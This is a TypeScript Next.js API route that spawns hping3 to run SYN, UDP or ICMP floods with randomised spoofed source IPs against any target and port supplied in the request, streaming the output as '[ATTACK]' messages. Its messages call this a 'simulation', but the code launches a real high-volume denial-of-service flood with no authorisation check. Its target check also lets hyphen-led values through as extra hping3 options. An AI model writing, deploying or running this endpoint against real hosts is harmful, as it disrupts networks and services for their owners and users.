import { NextResponse } from 'next/server';
import { spawn } from 'child_process';
import { getCommand } from '@/lib/os-utils';

export async function POST(req: Request) {
  try {
    const { target, port, mode } = await req.json();

    if (!target) {
      return NextResponse.json({ error: 'Target is required' }, { status: 400 });
    }

    // Basic validation to prevent command injection
    const isValidTarget = /^[a-zA-Z0-9.\-/]+$/.test(target);
    if (!isValidTarget) {
      return NextResponse.json({ error: 'Invalid target format' }, { status: 400 });
    }

    if (port && !/^[0-9]+$/.test(port)) {
      return NextResponse.json({ error: 'Invalid port format' }, { status: 400 });
    }

    const encoder = new TextEncoder();
    
    const stream = new ReadableStream({
      async start(controller) {
        let isActive = true;

        const safeEnqueue = (msg: string) => {
          if (isActive) {
            try {
              controller.enqueue(encoder.encode(msg));
            } catch (e) {
              isActive = false;
            }
          }
        };

        const safeClose = () => {
          if (isActive) {
            isActive = false;
            try {
              controller.close();
            } catch (e) {}
          }
        };

        try {
          // hping3 -S --flood --rand-source -p <port> <target>
          // Note: This is an EXTREMELY high-volume tool.
          let hpingArgs = ['-S', '--flood', '--rand-source', target];
          
          if (port) {
            hpingArgs.push('-p', port);
          }

          if (mode === 'udp') {
            hpingArgs = ['--udp', '--flood', '--rand-source', target];
          } else if (mode === 'icmp') {
            hpingArgs = ['--icmp', '--flood', '--rand-source', target];
          }
          
          const { cmd, args } = getCommand('hping3', hpingArgs);
          const proc = spawn(cmd, args);
          
          safeEnqueue(`[ATTACK] Initializing ${mode?.toUpperCase() || 'SYN'} Flood simulation...\n`);
          safeEnqueue(`[ATTACK] Target: ${target}${port ? `:${port}` : ''}\n`);
          safeEnqueue(`[ATTACK] Mode: Flood (+Random Source IP)\n\n`);

          proc.stdout.on('data', (data) => {
            safeEnqueue(data.toString());
          });

          proc.stderr.on('data', (data) => {
            safeEnqueue(data.toString());
          });

          proc.on('close', (code) => {
            safeEnqueue(`\n[ATTACK] Simulation stopped (Code: ${code})\n`);
            safeClose();
          });
          
          proc.on('error', (err) => {
            safeEnqueue(`\nError starting attack: ${err.message}. Is hping3 installed?\n`);
            safeClose();
          });

          return () => {
            if (proc) proc.kill('SIGTERM');
            safeClose();
          };

        } catch (err: any) {
          safeEnqueue(`Fatal Error: ${err.message}`);
          safeClose();
        }
      }
    });

    return new Response(stream, {
      headers: {
        'Content-Type': 'text/event-stream',
        'Cache-Control': 'no-cache',
        'Connection': 'keep-alive'
      }
    });

  } catch (err: any) {
    return NextResponse.json({ error: 'Internal Server Error', details: err.message }, { status: 500 });
  }
}
